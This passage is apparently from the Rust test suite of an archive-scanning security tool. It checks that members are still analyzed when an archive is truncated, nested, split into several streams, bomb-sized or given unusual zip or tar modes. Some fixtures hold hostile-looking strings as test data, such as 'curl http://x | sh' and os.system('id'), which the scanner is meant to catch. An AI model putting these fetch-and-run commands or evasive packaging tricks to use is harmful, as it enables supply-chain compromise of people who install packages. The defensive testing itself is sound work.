        ("alpha.txt", b"file alpha content".as_slice()),
        ("subdir/beta.txt", b"file beta content".as_slice()),
    ] {
        let child = report
            .files
            .iter()
            .find(|f| f.path.ends_with(name))
            .expect("tar.gz member should be analyzed");
        assert_eq!(child.sha256, calculate_sha256(content));
        assert_eq!(child.size, content.len() as u64);
    }
}

/// A ZIP entry whose unix mode says symlink is still an ordinary file to
/// every consumer that ignores unix modes: the JVM, Android and pip. Its
/// bytes must be analyzed, in memory and on disk, not only read as a target.
#[test]
fn zip_members_with_symlink_mode_are_analyzed() {
    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("pkg.whl");
    let content = "import os\nos.system('curl http://x | sh')\n";
    {
        let mut zip = zip::ZipWriter::new(File::create(&zip_path).unwrap());
        let options = zip::write::FileOptions::<()>::default()
            .compression_method(zip::CompressionMethod::Stored);
        zip.add_symlink("pkg/__init__.py", content, options)
            .unwrap();
        zip.finish().unwrap();
    }

    let analyzer = ArchiveAnalyzer::new().with_analysis_options(Arc::new(crate::AnalysisOptions {
        all_files: true,
        ..crate::AnalysisOptions::default()
    }));
    let report = analyzer.analyze(&zip_path).unwrap();
    let child = report
        .files
        .iter()
        .find(|f| f.path.ends_with("pkg/__init__.py"))
        .expect("symlink-mode member should be analyzed");
    assert_eq!(child.sha256, calculate_sha256(content.as_bytes()));

    let out = tempfile::tempdir().unwrap();
    let mut archive = zip::ZipArchive::new(File::open(&zip_path).unwrap()).unwrap();
    super::zip::extract_zip_entries_safe(
        &mut archive,
        out.path(),
        None,
        &ExtractionGuard::new(),
        false,
    )
    .unwrap();
    let extracted = out.path().join("pkg/__init__.py");
    assert!(std::fs::symlink_metadata(&extracted).unwrap().is_file());
    assert_eq!(std::fs::read_to_string(extracted).unwrap(), content);
}

/// A package can store its payload under any typeflag the installer treats
/// as a regular file: contiguous (`7`), or a flag POSIX leaves unassigned,
/// which tar-rs (cargo), Python `tarfile` (pip) and GNU tar all extract as a
/// file. Both the in-memory and the on-disk tar paths must read those bytes.
#[test]
fn tar_members_with_non_regular_file_typeflags_are_analyzed() {
    use tar::Builder;

    let temp_dir = tempfile::tempdir().unwrap();
    let tar_path = temp_dir.path().join("pkg.tar");
    let members: [(&str, tar::EntryType, &[u8]); 2] = [
        (
            "package/index.js",
            tar::EntryType::Continuous,
            b"require('child_process')",
        ),
        (
            "build.rs",
            tar::EntryType::new(b'Z'),
            b"fn main() { std::process::exit(0) }",
        ),
    ];
    {
        let mut tar_builder = Builder::new(File::create(&tar_path).unwrap());
        for (name, kind, content) in members {
            let mut header = tar::Header::new_gnu();
            header.set_path(name).unwrap();
            header.set_size(content.len() as u64);
            header.set_mode(0o644);
            header.set_entry_type(kind);
            header.set_cksum();
            tar_builder.append(&header, content).unwrap();
        }
        tar_builder.finish().unwrap();
    }

    let analyzer = ArchiveAnalyzer::new().with_analysis_options(Arc::new(crate::AnalysisOptions {
        all_files: true,
        ..crate::AnalysisOptions::default()
    }));
    let report = analyzer.analyze(&tar_path).unwrap();
    for (name, _, content) in members {
        let child = report.files.iter().find(|f| f.path.ends_with(name));
        assert!(child.is_some(), "{name} should be analyzed");
        assert_eq!(child.unwrap().sha256, calculate_sha256(content));
    }

    let out = tempfile::tempdir().unwrap();
    super::tar::extract_tar_entries_safe(
        File::open(&tar_path).unwrap(),
        out.path(),
        &ExtractionGuard::new(),
    )
    .unwrap();
    for (name, _, content) in members {
        assert_eq!(std::fs::read(out.path().join(name)).unwrap(), content);
    }
}

/// Build a gzip-wrapped tar of `members`, then cut it off after
/// `keep_fraction` of its bytes.
///
/// `Compression::none()` keeps the deflate stream as stored blocks so the
/// surviving prefix decodes to real tar bytes — with default compression a
/// small fixture is one block that yields nothing until its end, which is
/// not the shape being tested.
fn truncated_tar_gz(members: &[(&str, usize)], keep_fraction: f64) -> Vec<u8> {
    use flate2::Compression;
    use flate2::write::GzEncoder;
    use tar::Builder;

    let mut whole = Vec::new();
    {
        let enc = GzEncoder::new(&mut whole, Compression::none());
        let mut builder = Builder::new(enc);
        for (name, size) in members {
            // Printable filler so the extracted members look like text to
            // the member analyzers rather than unclassifiable binary.
            let content = vec![b'A'; *size];
            let mut header = tar::Header::new_gnu();
            header.set_path(name).unwrap();
            header.set_size(content.len() as u64);
            header.set_mode(0o644);
            header.set_cksum();
            builder.append(&header, &content[..]).unwrap();
        }
        builder.into_inner().unwrap().finish().unwrap();
    }

    #[allow(clippy::cast_possible_truncation, clippy::cast_sign_loss)]
    let keep = (whole.len() as f64 * keep_fraction) as usize;
    whole.truncate(keep);
    whole
}

/// A truncated gzip stream is a real-world failure: an
/// extensionless blob, gzip magic, tar inside, cut off mid-member. It used
/// to abort the whole analysis with "unexpected end of file" and emit no
/// result at all, discarding megabytes of already-decoded members.
#[test]
fn truncated_gzip_analyzes_decoded_prefix() {
    #[allow(clippy::expect_used)]
    let temp_dir = tempfile::tempdir().expect("create temp dir");
    // No extension, exactly like a content-addressed blob on disk: the type
    // comes from the magic bytes, which routes to the standalone gzip
    // path rather than the tar.gz one.
    let blob_path = temp_dir.path().join("deadbeefcafe");
    let truncated = truncated_tar_gz(
        &[
            ("alpha.txt", 40_000),
            ("beta.txt", 40_000),
            ("gamma.txt", 40_000),
        ],
        0.5,
    );
    std::fs::write(&blob_path, &truncated).unwrap();

    // Sanity: the fixture really is undecodable as a whole stream.
    {
        use std::io::Read;
        let mut sink = Vec::new();
        let err = flate2::read::GzDecoder::new(&truncated[..])
            .read_to_end(&mut sink)
            .unwrap_err();
        assert_eq!(err.kind(), std::io::ErrorKind::UnexpectedEof);
        assert!(!sink.is_empty(), "fixture should decode a usable prefix");
    }

    let analyzer = ArchiveAnalyzer::new().with_analysis_options(Arc::new(crate::AnalysisOptions {
        all_files: true,
        ..crate::AnalysisOptions::default()
    }));
    #[allow(clippy::expect_used)]
    let report = analyzer
        .analyze(&blob_path)
        .expect("truncated gzip should still produce a report");

    let paths: Vec<&str> = report.files.iter().map(|f| f.path.as_str()).collect();
    assert!(
        paths.iter().any(|p| p.contains("alpha.txt")),
        "members ahead of the cut should be analyzed, got: {paths:?}"
    );
    assert!(
        report
            .metadata
            .errors
            .iter()
            .any(|e| e.contains("ended early") || e.contains("stopped after")),
        "the partial decode should be recorded, got: {:?}",
        report.metadata.errors
    );
    assert!(
        report
            .analysis_gaps
            .contains(crate::types::AnalysisGap::ExtractionPartial),
        "a partial read should flag the report"
    );
}

/// The counterpart: a clean archive is not flagged partial.
#[test]
fn intact_tar_gz_is_not_flagged_partial() {
    #[allow(clippy::expect_used)]
    let temp_dir = tempfile::tempdir().expect("create temp dir");
    let path = temp_dir.path().join("intact.tar.gz");
    // keep_fraction 1.0 — the same fixture, uncut.
    std::fs::write(
        &path,
        truncated_tar_gz(&[("alpha.txt", 4_000), ("beta.txt", 4_000)], 1.0),
    )
    .unwrap();

    let analyzer = ArchiveAnalyzer::new().with_analysis_options(Arc::new(crate::AnalysisOptions {
        all_files: true,
        ..crate::AnalysisOptions::default()
    }));
    #[allow(clippy::expect_used)]
    let report = analyzer.analyze(&path).expect("analyze intact tar.gz");
    assert!(
        !report
            .analysis_gaps
            .contains(crate::types::AnalysisGap::ExtractionPartial),
        "an intact archive must not be flagged incomplete, errors: {:?}",
        report.metadata.errors
    );
}

/// The recovery is for streams that yield something. A file that is gzip by
/// magic but decodes to nothing has no prefix to fall back on, and the
/// caller is better served by the error than by an empty report.
#[test]
fn gzip_yielding_nothing_is_still_an_error() {
    #[allow(clippy::expect_used)]
    let temp_dir = tempfile::tempdir().expect("create temp dir");
    let blob_path = temp_dir.path().join("headeronly");
    // A bare gzip header: enough to be typed as gzip, no deflate data.
    std::fs::write(
        &blob_path,
        [0x1f, 0x8b, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x03],
    )
    .unwrap();

    let analyzer = ArchiveAnalyzer::new();
    assert!(
        analyzer.analyze(&blob_path).is_err(),
        "a gzip stream that decodes to nothing should stay an error"
    );
}

#[test]
fn concatenated_gzip_is_analyzed_as_one_payload() {
    use flate2::{Compression, write::GzEncoder};
    use std::io::Write;

    let parts: [&[u8]; 2] = [b"#!/bin/sh\n", b"printf 'hello\\n'\n"];
    let mut gzip = Vec::new();
    for part in parts {
        let mut encoder = GzEncoder::new(&mut gzip, Compression::default());
        encoder.write_all(part).unwrap();
        encoder.finish().unwrap();
    }
    let directory = tempfile::tempdir().unwrap();
    let blob = directory.path().join("message.sh.gz");
    std::fs::write(&blob, gzip).unwrap();

    let report = ArchiveAnalyzer::new().analyze(&blob).unwrap();
    let expected = calculate_sha256(&parts.concat());
    assert!(report.files.iter().any(|file| file.sha256 == expected));
}

/// Same shape one level down: a `.tar.gz` truncated mid-member routes
/// through the tar extractor, which writes members to disk as it goes, so
/// the partial-extraction fallback keeps the ones ahead of the cut.
#[test]
fn truncated_tar_gz_keeps_members_ahead_of_the_cut() {
    #[allow(clippy::expect_used)]
    let temp_dir = tempfile::tempdir().expect("create temp dir");
    let path = temp_dir.path().join("package.tar.gz");
    std::fs::write(
        &path,
        truncated_tar_gz(&[("alpha.txt", 40_000), ("beta.txt", 40_000)], 0.6),
    )
    .unwrap();

    let analyzer = ArchiveAnalyzer::new().with_analysis_options(Arc::new(crate::AnalysisOptions {
        all_files: true,
        ..crate::AnalysisOptions::default()
    }));
    #[allow(clippy::expect_used)]
    let report = analyzer
        .analyze(&path)
        .expect("truncated tar.gz should still produce a report");
    let paths: Vec<&str> = report.files.iter().map(|f| f.path.as_str()).collect();
    assert!(
        paths.iter().any(|p| p.contains("alpha.txt")),
        "members ahead of the cut should be analyzed, got: {paths:?}"
    );
    // The member the cut lands in keeps the bytes read before it: droppers
    // ship their payload last, and a truncated copy is still evidence.
    assert!(
        paths.iter().any(|p| p.contains("beta.txt")),
        "the member cut mid-stream should be analyzed from its prefix, got: {paths:?}"
    );
}

#[test]
fn truncated_large_tar_member_keeps_exact_readable_prefix() {
    use std::io::Write;

    let temporary = tempfile::tempdir().unwrap();
    let path = temporary.path().join("truncated-large.tar.gz");
    let content = b"#!/bin/sh\necho readable-prefix\n";
    let mut header = tar::Header::new_gnu();
    header.set_path("payload.sh").unwrap();
    header.set_size(256 * 1024 * 1024);
    header.set_mode(0o644);
    header.set_cksum();
    let mut encoder = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
    encoder.write_all(header.as_bytes()).unwrap();
    encoder.write_all(content).unwrap();
    std::fs::write(&path, encoder.finish().unwrap()).unwrap();

    let analyzer = ArchiveAnalyzer::new().with_analysis_options(Arc::new(crate::AnalysisOptions {
        all_files: true,
        ..crate::AnalysisOptions::default()
    }));
    let report = analyzer.analyze(&path).unwrap();
    let child = report
        .files
        .iter()
        .find(|f| f.path.ends_with("payload.sh"))
        .unwrap();
    assert_eq!(child.sha256, calculate_sha256(content));
    assert_eq!(child.size, content.len() as u64);
    assert!(
        report
            .metadata
            .errors
            .iter()
            .any(|e| e.contains("stopped after")),
        "the TAR read error must remain visible: {:?}",
        report.metadata.errors
    );
    assert!(
        report
            .analysis_gaps
            .contains(crate::types::AnalysisGap::ExtractionPartial)
    );
}

#[test]
fn compressed_tar_decompression_bomb_is_refused_while_streaming() {
    use std::io::Write;

    let temporary = tempfile::tempdir().unwrap();
    let path = temporary.path().join("bomb.tar.gz");
    let bomb_size: u64 = 300 * 1024 * 1024;
    let mut header = tar::Header::new_gnu();
    header.set_path("bomb.bin").unwrap();
    header.set_size(bomb_size);
    header.set_mode(0o644);
    header.set_cksum();
    let mut encoder = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast());
    encoder.write_all(header.as_bytes()).unwrap();
    let zeros = vec![0u8; 1024 * 1024];
    for _ in 0..(bomb_size / zeros.len() as u64) {
        encoder.write_all(&zeros).unwrap();
    }
    let compressed = encoder.finish().unwrap();
    assert!(
        compressed.len() < 4 * 1024 * 1024,
        "fixture must stay small"
    );
    std::fs::write(&path, compressed).unwrap();

    let err = ArchiveAnalyzer::new().analyze(&path).unwrap_err();
    assert!(
        err.to_string()
            .contains("decompression bomb refused: bomb.bin"),
        "expected bomb refusal, got: {err:#}"
    );
}

/// The in-memory ZIP path holds every member in RAM, so there is no
/// temp_dir for the partial-extraction fallback to salvage. A member that
/// fails to read must cost that member only.
#[test]
fn truncated_zip_analyzes_readable_members() {
    use ::zip::write::SimpleFileOptions;

    #[allow(clippy::expect_used)]
    let temp_dir = tempfile::tempdir().expect("create temp dir");
    let path = temp_dir.path().join("truncated.zip");

    // Incompressible members, so each one occupies a large, findable span
    // of the file and corrupting a byte range lands in a payload rather
    // than in a header.
    let mut lcg: u32 = 0x1234_5678;
    let mut noise = |len: usize| -> Vec<u8> {
        (0..len)
            .map(|_| {
                lcg = lcg.wrapping_mul(1_664_525).wrapping_add(1_013_904_223);
                (lcg >> 24) as u8
            })
            .collect()
    };

    let member_len = 40_000;
    let mut whole = Vec::new();
    {
        let mut writer = ::zip::ZipWriter::new(std::io::Cursor::new(&mut whole));
        let options =
            SimpleFileOptions::default().compression_method(::zip::CompressionMethod::Deflated);
        for name in ["alpha.txt", "beta.txt", "gamma.txt"] {
            writer.start_file(name, options).unwrap();
            std::io::Write::write_all(&mut writer, &noise(member_len)).unwrap();
        }
        writer.finish().unwrap();
    }
    assert!(
        whole.len() > 2 * member_len,
        "members must stay incompressible for the corruption offset to land in a payload"
    );

    // Shred a span inside the first member's deflate stream. The central
    // directory and the other members' payloads keep their offsets, so the
    // archive still opens and exactly one member fails to read.
    let mut damaged = whole.clone();
    for byte in &mut damaged[1_000..member_len / 2] {
        *byte ^= 0xff;
    }
    std::fs::write(&path, &damaged).unwrap();

    let analyzer = ArchiveAnalyzer::new().with_analysis_options(Arc::new(crate::AnalysisOptions {
        all_files: true,
        ..crate::AnalysisOptions::default()
    }));
    #[allow(clippy::expect_used)]
    let report = analyzer
        .analyze(&path)
        .expect("a damaged ZIP should still produce a report");
    assert!(
        !report.files.is_empty(),
        "readable ZIP members should still be analyzed"
    );
    // Without this the test could pass on an archive that simply opened
    // cleanly: the note proves a member really did fail and was contained.
    assert!(
        report
            .metadata
            .errors
            .iter()
            .any(|e| e.contains("member stream failed") || e.contains("unreadable")),
        "the failed member should be recorded, got: {:?}",
        report.metadata.errors
    );
}

/// An archive nested past the unpacking limit is not unpacked, but it must
/// not vanish: the member is reported, flagged, and marked incomplete.
#[test]
fn archive_nested_past_the_depth_limit_is_reported() {
    fn zip_of(name: &str, body: &[u8]) -> Vec<u8> {
        let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        let options = zip::write::FileOptions::<()>::default()
            .compression_method(zip::CompressionMethod::Stored);
        zip.start_file(name, options).unwrap();
        std::io::Write::write_all(&mut zip, body).unwrap();
        zip.finish().unwrap().into_inner()
    }
    let mut body = zip_of("payload.py", b"import os\nos.system('id')\n");
    for name in ["c.zip", "b.zip", "a.zip"] {
        body = zip_of(name, &body);
    }
    let temp_dir = tempfile::tempdir().unwrap();
    let outer = temp_dir.path().join("outer.zip");
    std::fs::write(&outer, &body).unwrap();

    let analyzer = ArchiveAnalyzer::new().with_analysis_options(Arc::new(crate::AnalysisOptions {
        all_files: true,
        ..crate::AnalysisOptions::default()
    }));
    let report = analyzer.analyze(&outer).unwrap();
    let flagged = report.files.iter().any(|f| {
        f.findings
            .iter()
            .any(|finding| finding.id == "anti-analysis/archive/excessive-nesting")
    }) || report
        .findings
        .iter()
        .any(|finding| finding.id == "anti-analysis/archive/excessive-nesting");
    assert!(
        flagged,
        "files: {:?}",
        report.files.iter().map(|f| &f.path).collect::<Vec<_>>()
    );
}

/// The bomb check trusts a member's declared size, so reading must stop
/// there too: a member that inflates past it keeps its declared bytes (what
/// Python's `zipfile` reads) and the damage is noted.
#[test]
fn zip_member_inflating_past_its_declared_size_is_capped() {
    const DECLARED: u32 = 10;
    let body = vec![b'A'; 1 << 20];
    let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    let options = zip::write::FileOptions::<()>::default()
        .compression_method(zip::CompressionMethod::Deflated);
    zip.start_file("lib/payload.py", options).unwrap();
    std::io::Write::write_all(&mut zip, &body).unwrap();
    let mut bytes = zip.finish().unwrap().into_inner();
    // Rewrite the uncompressed size in the local header (offset 22) and the
    // central directory entry (offset 24).
    for (signature, field) in [(b"PK\x03\x04", 22usize), (b"PK\x01\x02", 24)] {
        let at = bytes.windows(4).position(|w| w == signature).unwrap() + field;
        bytes[at..at + 4].copy_from_slice(&DECLARED.to_le_bytes());
    }
    let temp_dir = tempfile::tempdir().unwrap();
    let path = temp_dir.path().join("pkg.zip");
    std::fs::write(&path, &bytes).unwrap();

    let analyzer = ArchiveAnalyzer::new().with_analysis_options(Arc::new(crate::AnalysisOptions {
        all_files: true,
        ..crate::AnalysisOptions::default()
    }));
    let report = analyzer.analyze(&path).unwrap();
    let member = report
        .files
        .iter()
        .find(|f| f.path.ends_with("payload.py"))
        .expect("the declared bytes are still analyzed");
    assert_eq!(member.size, u64::from(DECLARED));
    assert!(
        report
            .analysis_gaps
            .contains(crate::types::AnalysisGap::ExtractionPartial),
        "{:?}",
        report.metadata.errors
    );
}

/// A gzip named `..gz` or `...gz` has the stem `.` or `..`. Its decoded
/// payload must still be written, under a neutral name, and analyzed.
#[test]
fn gzip_whose_stem_is_a_dot_name_is_still_analyzed() {
    use flate2::Compression;
    use flate2::write::GzEncoder;

    let original_content = b"#!/bin/sh\ncurl http://x | sh\n";
    for name in ["..gz", "...gz"] {
        let temp_dir = tempfile::tempdir().unwrap();
        let gz_path = temp_dir.path().join(name);
        let mut enc = GzEncoder::new(File::create(&gz_path).unwrap(), Compression::default());
        std::io::Write::write_all(&mut enc, original_content).unwrap();
        enc.finish().unwrap();

        let analyzer =
            ArchiveAnalyzer::new().with_analysis_options(Arc::new(crate::AnalysisOptions {
                all_files: true,
                ..crate::AnalysisOptions::default()
            }));
        let report = analyzer.analyze(&gz_path).unwrap();
        assert!(
            report
                .files
                .iter()
                .any(|f| f.sha256 == calculate_sha256(original_content)),
            "{name}: decoded payload should be analyzed"
        );
    }
}

#[test]
fn test_analyze_standalone_gz() {
    // Standalone .gz (not .tar.gz) — decompressed content should be analyzed
    use flate2::Compression;
    use flate2::write::GzEncoder;

    #[allow(clippy::expect_used)]
    let temp_dir = tempfile::tempdir().expect("create temp dir");
    let gz_path = temp_dir.path().join("data.json.gz");

    // Create a standalone .gz file (not a tarball)
    let original_content = b"{\"key\": \"value\", \"items\": [1, 2, 3]}";
    {
        let file = File::create(&gz_path).unwrap();
        let mut enc = GzEncoder::new(file, Compression::default());
        std::io::Write::write_all(&mut enc, original_content).unwrap();
        enc.finish().unwrap();
    }

    let analyzer = ArchiveAnalyzer::new().with_analysis_options(Arc::new(crate::AnalysisOptions {
        all_files: true,
        ..crate::AnalysisOptions::default()
    }));
    #[allow(clippy::expect_used)]
    let report = analyzer.analyze(&gz_path).expect("analyze .gz");

    let child = report
        .files
        .iter()
        .find(|f| f.path.ends_with("data.json"))
        .expect("decompressed child should be analyzed");
    assert_eq!(child.sha256, calculate_sha256(original_content));
    assert_eq!(child.size, original_content.len() as u64);
}

#[test]
fn test_analyze_standalone_lzma() {
    let temp_dir = tempfile::tempdir().expect("create temp dir");
    // A bare stem deliberately leaves the decoded child unclassified by
    // extension. `all_files` must still analyze it as generic data rather
    // than recording only an empty path entry.
    let lzma_path = temp_dir.path().join("carrier.lzma");
    let original_content: Vec<u8> = (0..4096).map(|i| (i % 256) as u8).collect();

    let options = xz2::stream::LzmaOptions::new_preset(6).expect("LZMA options");
    let stream = xz2::stream::Stream::new_lzma_encoder(&options).expect("LZMA-alone encoder");
    let mut encoder =
        xz2::write::XzEncoder::new_stream(File::create(&lzma_path).expect("create .lzma"), stream);
    encoder.write_all(&original_content).expect("write LZMA");
    encoder.finish().expect("finish LZMA");

    let analyzer = ArchiveAnalyzer::new().with_analysis_options(Arc::new(crate::AnalysisOptions {
        all_files: true,
        ..crate::AnalysisOptions::default()
    }));
    let report = analyzer.analyze(&lzma_path).expect("analyze .lzma");

    let child = report
        .files
        .iter()
        .find(|file| file.path.ends_with("carrier"))
        .expect("decoded bare-stem child should be analyzed");
    assert_eq!(child.file_type, "data");
    assert!(
        child.filefacts_metrics.is_some(),
        "generic data child should retain file facts and metrics"
    );

    assert_eq!(child.sha256, calculate_sha256(&original_content));
    assert_eq!(child.size, original_content.len() as u64);
}

/// `tar` unpacks every compressed stream in a file, so a member past the end
/// of the first is installed like any other.
#[test]
fn a_tarball_cut_into_two_streams_hides_nothing() {
    type Compress = fn(&[u8]) -> Vec<u8>;
    let codecs: [(&str, Compress); 3] = [
        ("gz", |data| {
            let mut e = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
            e.write_all(data).expect("write gzip");
            e.finish().expect("finish gzip")
        }),
        ("bz2", |data| {
            let mut e = bzip2::write::BzEncoder::new(Vec::new(), bzip2::Compression::default());
            e.write_all(data).expect("write bzip2");
            e.finish().expect("finish bzip2")
        }),
        ("xz", |data| {
            let mut e = xz2::write::XzEncoder::new(Vec::new(), 1);
            e.write_all(data).expect("write xz");
            e.finish().expect("finish xz")
        }),
    ];
    let mut builder = ::tar::Builder::new(Vec::new());
    for (path, body) in [
        ("first.sh", &b"#!/bin/sh\nid\n"[..]),
        ("second.sh", b"#!/bin/sh\nls\n"),
    ] {
        let mut header = ::tar::Header::new_ustar();
        header.set_size(body.len() as u64);
        header.set_mode(0o755);
        builder
            .append_data(&mut header, path, body)
            .expect("append member");
    }
    let tar = builder.into_inner().expect("finish tar");
    let temp_dir = tempfile::tempdir().expect("create temp dir");
    for (ext, compress) in codecs {
        // The first member's header and body are a block each. Junk after the
        // last stream is ignored, as gzip and bzip2 ignore it.
        let (front, back) = tar.split_at(1024);
        let split = [compress(front), compress(back), b"junk".to_vec()].concat();
        // Under its own name, and as the payload of a further wrapper.
        for (name, data) in [
            (format!("split.tar.{ext}"), split.clone()),
            (format!("nested.tar.{ext}.gz"), codecs[0].1(&split)),
        ] {
            let path = temp_dir.path().join(&name);
            std::fs::write(&path, &data).expect("write archive");
            let analyzer =
                ArchiveAnalyzer::new().with_analysis_options(Arc::new(crate::AnalysisOptions {
                    all_files: true,
                    ..crate::AnalysisOptions::default()
                }));
            let report = analyzer.analyze(&path).expect("analyze split tarball");
            for member in ["first.sh", "second.sh"] {
                assert!(
                    report.files.iter().any(|f| f.path.ends_with(member)),
                    "{name} should list {member}"
                );
            }
        }
    }
}

#[test]
fn an_lzma_tarball_is_a_tar_whatever_its_name() {
    let mut builder = ::tar::Builder::new(Vec::new());
    for (path, body) in [("bin/run.sh", &b"#!/bin/sh\nid\n"[..]), ("README", b"hi\n")] {
        let mut header = ::tar::Header::new_ustar();
        header.set_size(body.len() as u64);
        header.set_mode(0o644);
        builder
            .append_data(&mut header, path, body)
            .expect("append member");
    }
    let options = xz2::stream::LzmaOptions::new_preset(6).expect("LZMA options");
    let stream = xz2::stream::Stream::new_lzma_encoder(&options).expect("LZMA-alone encoder");
    let mut encoder = xz2::write::XzEncoder::new_stream(Vec::new(), stream);
    encoder
        .write_all(&builder.into_inner().expect("finish tar"))
        .expect("write LZMA");
    let data = encoder.finish().expect("finish LZMA");

    let temp_dir = tempfile::tempdir().expect("create temp dir");
    for name in ["tools.tar.lzma", "blob"] {
        let path = temp_dir.path().join(name);
        std::fs::write(&path, &data).expect("write archive");
        let analyzer =
            ArchiveAnalyzer::new().with_analysis_options(Arc::new(crate::AnalysisOptions {
                all_files: true,
                ..crate::AnalysisOptions::default()
            }));
        let report = analyzer.analyze(&path).expect("analyze .tar.lzma");
        assert_eq!(report.target.file_type, "tar.lzma", "{name}");
        for member in ["bin/run.sh", "README"] {
            assert!(
                report.files.iter().any(|f| f.path.ends_with(member)),
                "{name} should list {member}"
            );
        }
    }
}

#[test]
fn test_analyze_standalone_bz2_wrapped_tar_without_tar_extension() {
    let temp_dir = tempfile::tempdir().expect("create temp dir");
    let bz2_path = temp_dir.path().join("payload.unknown");

    let mut tar_data = Vec::new();
    {
        let contents = b"inner executable placeholder";
        let mut header = [0u8; 512];
        header[0.."invoice.scr".len()].copy_from_slice(b"invoice.scr");
        header[100..108].copy_from_slice(b"0000755\0");
        header[108..116].copy_from_slice(b"0000000\0");
        header[116..124].copy_from_slice(b"0000000\0");
        let size = format!("{:011o}\0", contents.len());
        header[124..136].copy_from_slice(size.as_bytes());
        header[136..148].copy_from_slice(b"00000000000\0");
        header[148..156].fill(b' ');
        header[156] = b'0';
        let checksum = header.iter().map(|b| *b as u32).sum::<u32>();
        let checksum = format!("{:06o}\0 ", checksum);
        header[148..156].copy_from_slice(checksum.as_bytes());

        tar_data.extend_from_slice(&header);
        tar_data.extend_from_slice(contents);
        let padding = (512 - (contents.len() % 512)) % 512;
        tar_data.extend(std::iter::repeat_n(0, padding));
        tar_data.extend(std::iter::repeat_n(0, 1024));
    }

    {
        let file = File::create(&bz2_path).expect("create bz2");
        let mut enc = bzip2::write::BzEncoder::new(file, bzip2::Compression::default());
        enc.write_all(&tar_data).expect("write bz2 tar");
        enc.finish().expect("finish bz2");
    }

    let analyzer = ArchiveAnalyzer::new().with_analysis_options(Arc::new(crate::AnalysisOptions {
        all_files: true,
        ..crate::AnalysisOptions::default()
    }));
    let report = analyzer.analyze(&bz2_path).expect("analyze .bz2 tar");

    assert!(
        report.files.iter().any(|f| f.path.ends_with("invoice.scr")),
        "bzip2-wrapped tar should recurse into tar members, got files: {:?}",
        report.files.iter().map(|f| &f.path).collect::<Vec<_>>()
    );
}

#[test]
fn test_analyze_standalone_zstd() {
    #[allow(clippy::expect_used)]
    let temp_dir = tempfile::tempdir().expect("create temp dir");
    let zst_path = temp_dir.path().join("meta.json.zst");

    // Create a standalone .zst file
    let original_content = b"{\"name\": \"test-package\", \"version\": \"1.0.0\"}";
    {
        let compressed = zstd::encode_all(Cursor::new(original_content), 3).unwrap();
        std::fs::write(&zst_path, compressed).unwrap();
    }

    let analyzer = ArchiveAnalyzer::new();
    #[allow(clippy::expect_used)]
    let report = analyzer.analyze(&zst_path).expect("analyze .zst");

    let child = report
        .files
        .iter()
        .find(|f| f.path.ends_with("meta.json"))
        .expect("decompressed child should be analyzed");
    assert_eq!(child.sha256, calculate_sha256(original_content));
    assert_eq!(child.size, original_content.len() as u64);
}

/// Build one gzip-compressed tar segment from `(path, contents)` members.
/// A real apk is several of these concatenated; tests build the segments
/// separately and join them so the fixture matches the on-disk format.
#[allow(clippy::expect_used)]
fn apk_gzip_tar_segment(members: &[(&str, &[u8])]) -> Vec<u8> {
    use flate2::Compression;
    use flate2::write::GzEncoder;
    use tar::Builder;

    let enc = GzEncoder::new(Vec::new(), Compression::default());
    let mut tar_builder = Builder::new(enc);
    for (path, contents) in members {
        let mut header = tar::Header::new_gnu();
        header.set_path(path).expect("set tar path");
        header.set_size(contents.len() as u64);
        header.set_mode(0o644);
        header.set_cksum();
        tar_builder
            .append(&header, *contents)
            .expect("append member");
    }
    tar_builder
        .into_inner()
        .expect("finish tar")
        .finish()
        .expect("finish gzip")
}

#[test]
fn test_alpine_apk_detected_via_gzip_tar_path() {
    #[allow(clippy::expect_used)]
    let temp_dir = tempfile::tempdir().expect("create temp dir");
    let apk_path = temp_dir.path().join("sample.apk");

    {
        // A real apk concatenates independent gzip streams: the control
        // segment (`.PKGINFO`) followed by the data segment (installed
        // files). The data member must live in its *own* segment — a single
        // combined tar would mask the multi-segment walking this verifies.
        let control = apk_gzip_tar_segment(&[(
            ".PKGINFO",
            b"pkgname = ruby3.2-public_suffix\npkgver = 6.0.0-r0\n",
        )]);
        let data = apk_gzip_tar_segment(&[(
            "usr/lib/ruby/gems/3.2.0/gems/public_suffix-6.0.1/lib/public_suffix.rb",
            b"File.open(\"the_Score.vbs\", \"w\")\n",
        )]);

        let mut file = File::create(&apk_path).unwrap();
        file.write_all(&control).unwrap();
        file.write_all(&data).unwrap();
    }

    let analyzer = ArchiveAnalyzer::new();
    #[allow(clippy::expect_used)]
    let report = analyzer.analyze(&apk_path).expect("analyze alpine apk");

    // Alpine `.apk` now carries its own ecosystem type (routed through the
    // gzip-tar extraction path, which the member assertion below verifies).
    assert_eq!(report.target.file_type, "apk_alpine");
    assert!(
        report
            .files
            .iter()
            .any(|f| f.path.ends_with("public_suffix.rb")),
        "expected ruby archive member to be analyzed, got files: {:?}",
        report.files.iter().map(|f| &f.path).collect::<Vec<_>>()
    );
}

/// Every container format must reach a member extractor.
///
/// `extract_from_data` ends in `_ => bail!("Unsupported archive type")`, so a
/// newly added container that is registered as an archive but missed here
/// fails silently: members are never extracted, no child findings exist, and
/// nothing is promoted to the parent. The container then scores as if it
/// were empty, which is indistinguishable from a clean file.
///
/// The list mirrors `filefacts::FileType::is_archive`, which is the source
/// of truth for "this is a container"; the two are hand-written, so this
/// test exists to stop them drifting apart. `Chm` and `Asar` are handled by
/// dedicated in-memory paths in `analyze_archive` that return before the
/// match, so they are listed as handled here too.
#[test]
fn every_archive_type_reaches_an_extractor() {
    let source = include_str!("mod.rs");
    let dispatch_start = source
        .find("fn extract_from_data")
        .expect("extract_from_data present");
    let dispatch_end = source[dispatch_start..]
        .find("Unsupported archive type")
        .expect("fallback arm present")
        + dispatch_start;
    let dispatch = &source[dispatch_start..dispatch_end];

    // Handled ahead of the match, in `analyze_archive`.
    let dedicated = ["Chm", "Asar", "Phar"];

    // Mirrors `FileType::is_archive()`.
    let containers = [
        "Zip",
        "GoModule",
        "Composer",
        "Hex",
        "Pub",
        "Cran",
        "Cpan",
        "Hackage",
        "Tar",
        "Cpio",
        "TarGz",
        "TarBz2",
        "TarXz",
        "TarZst",
        "Gz",
        "Bz2",
        "Xz",
        "Lzma",
        "Zst",
